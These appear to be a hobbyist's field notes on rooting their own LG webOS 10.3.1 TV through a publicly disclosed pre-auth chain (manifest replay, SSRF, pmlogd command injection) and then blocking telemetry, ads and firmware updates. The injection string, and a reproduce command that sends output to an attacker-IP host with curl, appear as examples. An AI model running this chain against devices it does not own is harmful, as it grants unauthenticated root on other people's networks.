# Field notes: rooting and locking down an LG 50UR8000AUA on webOS 10.3.1

**Status:** root achieved and the kit applied on a real set, November 2026.
No Developer Mode app, no LG account, no PIN, no USB stick, no user interaction on the TV.

| | |
|---|---|
| Model | LG 50UR8000AUA |
| OS | webOS **10.3.1** (not 23 — LG upgraded this 2023 set) |
| Kernel | `5.4.268-294.24.papikonda.2` |
| RAM | 1.25 GB, ~259 MB available after cleanup (was 242) |
| Access | root SSH on :22, **key-only** |

---

## How it was rooted

The public chain that worked is the **pre-auth `sync-demo` chain** published by
[SSD Secure Disclosure](https://ssd-disclosure.com/lg-webos-sync-demo-preauth-rce/) on 2026-10-12
(no CVE assigned). Three steps, none needing a PIN:

1. **`sync-demo` LG-signed manifest replay** — replaying the manifest that ships inside the
   built-in `com.webos.app.sync-demo` makes the second-screen gateway trust the signature and
   follow the `STB_INTERNAL_CONNECTION` path, which **skips the pairing PIN** and hands out a
   SECURE-tier client-key.
2. **`cmp-client` SSRF** — that key launches `com.webos.app.cmp-client` with
   `interactiveUrl` pointing at our page. The app does not validate where it navigates, and the
   loaded page keeps its `PalmServiceBridge` to the TV's system services.
3. **`pmlogd` command injection** — `collectAllLog` interpolates `targetDir` into a shell command
   string. `targetDir = "X;<cmd>;#"` runs `<cmd>` inside `PmLogDaemon`, **as root**.

Everything before this failed on 10.3.1 and is documented in [lgtv-no-root.md](lgtv-no-root.md): `jsserver`
is gone, the V8 12.0 primitive dies compiling `rw.wasm`, and DejaVuln/faultmanager are patched.

## What is applied now

Verified with `scripts/30-verify.sh` — **23 passed, 0 failed**, 8 warnings (all "not applicable
on this firmware" or "daemon still alive but DNS-dead"):

| Layer | State |
|---|---|
| `/etc/hosts` blocklist | 60 telemetry/OTA names, bind-mounted; `wget http://snu.lge.com/` → `Connection refused` |
| HBC update blocker | `webosbrew_block_updates` set |
| Telemetry spools | `/tmp/rdxd`, `/tmp/uploadd`, `/var/spool/rdxd`, `/var/spool/uploadd` = RO tmpfs |
| Daemons neutered | `admanager`, `uploadd`, `rdxd`, `remotelogger`, `update` — binaries bind-masked, processes dead |
| `sdx` | left running, but every endpoint refuses; ~5% CPU. Add to `DAEMONS` in 10-lockdown.sh if you want it dead too |
| Ad/ACR apps | 14 hidden via LG's own `blockedSystemAppList` (adoverlay, adoverlayex, acr*, adhdmi*, fooddelivery, videoads, renewupdate, remoteservice) |
| Consent | eula `allowed`/`accepted` → false, ACR opt-out marker written, voice/usage/cookie keys declined |
| Preloads | `lgchannels`, `browser`, `netflix` preload disabled |
| SSH | dropbear `-s` (key-only). Password auth refused: `Permission denied (publickey)` |
| Telnet | **disabled** (`webosbrew_telnet_disabled` set, telnetd killed) |

`update` is the firmware updater (`/usr/sbin/update`, present since 2011). Its binary is
masked, so an OTA cannot stage even if DNS were bypassed.

## Boot persistence

> **Update: the boot hooks do run on this TV.** After a reboot, sshd came back, Homebrew
> Channel had rewritten `/etc/hosts` with its 4 update hosts, and both `init.d` hooks had run:
> `/var/lib/lg-lockout/boot.log` and `/var/lib/lg-speed/boot.log` show a run at every boot. Every
> run failed with `can't open '.../common.sh'`, because the installers copied the scripts but not
> `common.sh`. So after each reboot the full blocklist and the daemon masks were missing, the
> updater (`/usr/sbin/update`) ran, and admanager/acr2/uploadd/rdxd were all back. Fixed:
>
> - Both installers now copy `common.sh` next to the hook script.
> - The lockout hook now re-applies with the flags it was installed with (`--kill-daemons`).
> - `acr2` ignores SIGTERM, so the kit falls back to `kill -9`.
> - `neuter_binary` checked `/proc/mounts` for the source `empty`. That never matches, because a
>   file bind shows its block device, so every run stacked another bind. The binds propagate into
>   the app jails, and two runs left ~4,500 extra mounts and systemd at 100% CPU. It now skips any
>   path that is already a mount point in `mountinfo`.
>
> **Tested across a real reboot.** SSH was back after 49 s, and both hooks ran
> cleanly. Lockout: 61-name blocklist, block_updates, spools, all six daemons masked; admanager and
> acr2 never started. Speed: also turned `aiNudge` back off. At 3.5 min uptime: CPU 79% idle,
> systemd quiet, no respawns, 0 outbound internet connections, `30-verify.sh` 25 passed, 0 failed.
> Live Plus, Home Auto Launch and Auto Update stayed off. `relock.sh` is now only needed if SSH or
> Homebrew Channel itself stops coming back.
> The text below is the original analysis, from before the hooks were fixed.

webOS 10 has **no `start-devmode.sh`** for Homebrew Channel to hook, and the rootfs is a
read-only squashfs, so there is nowhere writable that the boot sequence executes. Anything that
claims otherwise on this firmware is guessing.

Consequence: **after a reboot**, the `/etc/hosts` mount, the daemon masks, the spool mounts and
sshd all disappear. `sdx`/`admanager` come back. The consent files and hidden-app list survive
(`/var` is persistent), but the enforcement does not.

### Re-locking takes one command

```sh
TV_IP=<tv-ip> MAC_IP=<this-computer-ip> lgtv/relock.sh   # PORT=... to override
```

It re-runs the pre-auth chain, then pushes the kit over that root channel and re-applies
`10-lockdown --kill-daemons --decline-consent` and `20-speed`, then kills the respawned daemons.
Tested end-to-end while rooted (idempotent). It does **not** re-enable SSH — if you want SSH
back after a reboot, add to the payload:

```sh
echo 1 > /var/luna/preferences/webosbrew_sshd_enabled
sh /media/developer/apps/usr/palm/services/org.webosbrew.hbchannel.service/startup.sh
```

## Update popup

The "latest version of the software is available" popup can still show once after a **full
boot**. Timeline from `/var/log/messages` on the boot where it appeared:

| Uptime | Event |
|---|---|
| ~45 s | `/usr/sbin/update` (started over the luna bus) runs its auto check |
| ~51 s | Homebrew Channel startup begins |
| ~55 s | `com.webos.app.alert` shows the popup; it stays up 120 s |
| ~59 s | lockout hook masks `update` and installs the blocklist |

The hook runs too late for that one check. Tried, and not enough:

- `support/softwareUpdateEnable=false`. The kit now sets it, but the popup still came.
- Closing the alert from the hook. notificationmgr refuses `closeAllAlerts` from the hook
  context, and SAM refuses closing `com.webos.app.alert` over SSAP (403). The watcher that tried
  this was removed from the kit.
- `closeAlert {alertId}` over the privileged SSAP session does close it, but needs the updater's
  alert id.

The next reboot showed no popup, so it is not every boot.

**What fixed it:** the first two fixes below. The router block is optional once they are in.

- **Quick Start+ on** (`option/quickStartMode=on`, privileged SSAP). Power-off now suspends
  instead of shutting down, so the lockdown stays in force and the updater gets no early window.
  Only a power cut or a reboot does a full boot.
- **LG's terms declined** with `lgtv/tools/decline_terms.py <tv-ip> apply`. The updater reads
  `eulaStatus.generalTermsAllowed` and skips its auto check when it is false. eula-service
  rebuilds `eulaStatus` at boot from `eulaInfoNetwork`, so the script clears both: every flag off
  except `networkAllowed`, every agreement not accepted. Agreeing to an LG "updated terms"
  prompt turns all of them back on, and the kit's `--decline-consent` sed only matches
  `"allowed"`/`"accepted"`, not `*Allowed`, so it does not catch this.
  - Tested across a full reboot: `generalTermsAllowed` stayed false, no agreement accepted,
    no `com.webos.app.alert` launch, the updater was not running when the hook ran.
  - Side effect: Home shows its terms guide on the top shelf (`NL_SHELF_TOP_GUIDE_SHOWN
    {"type":"eula"}`), and LG's smart features (Content Store, LG Channels, voice, ads) need the
    terms. Undo on the TV: Settings > General > System > Additional Settings > User Agreements.
- **Router block (optional).** Many ISP gateways filter by IP only, with no domain blocking.
  The LG update hosts sit on shared CDNs (AWS ELB, Akamai, CDNetworks) whose addresses rotate,
  so the only stable target is the hardcoded fallback `156.147.69.32`. With the terms declined
  the updater skips its auto check anyway, and its binary is masked from ~59 s, so this matters
  little. If your router runs dnsmasq, `lgtv/blocklists/dnsmasq-lg-telemetry.conf` blocks by name.

## Security notes

- The TV's root SSH is now **key-only**. Do not re-enable password auth: HBC's placeholder
  password is `alpine`, and until `authorized_keys` exists the startup script bind-mounts a
  shadow file containing it.
- HBC's startup script also **starts root telnet by default**. Left as found, that would have
  been an unauthenticated root shell on your LAN. It is now disabled; keep the flag.
- Your SSH private key is a root credential to your TV, and SSAP pairing keys grant remote
  control. Delete them when you no longer need remote access.
- The `/etc/hosts` block does **not** cover LG's hardcoded OTA fallback IP
  `156.147.69.32:8080`, and `iptables` cannot help — this kernel has no `ip_tables` module. That
  one needs a rule on your router (see "Update popup").

## Rollback

Over SSH, as root:

```sh
sh /tmp/scripts/90-rollback.sh --apply     # drops mounts, restores settings/consent/hidden apps
rm -f /var/luna/preferences/webosbrew_block_updates
reboot                                     # everything on-device resets anyway
```

A factory reset removes root and every change here (and all apps).

## Reproduce / audit

```sh
# 1. get root (pre-auth, no interaction)
cd lgtv/vendor/ssd   # SSD's public PoC, see lgtv/vendor/README.md
TV_IP=<tv> ATTACKER_IP=<mac> SHELL_CMD='id>/tmp/x;curl -s --data-binary @/tmp/x http://<mac>:9999/root' \
  uv run --with websockets python exploit.py

# 2. install the key + sshd, then use the kit normally
ssh -p 22 -i ~/.ssh/<your-tv-key> root@<tv>
sh /tmp/scripts/10-lockdown.sh --apply --kill-daemons --decline-consent
sh /tmp/scripts/20-speed.sh --apply
sh /tmp/scripts/30-verify.sh
```

Credit for the chain: **78ResearchLab** (3rd place, LG webOS category, TyphoonPWN 2026), published
by SSD Secure Disclosure. This repo only consumes the public PoC.
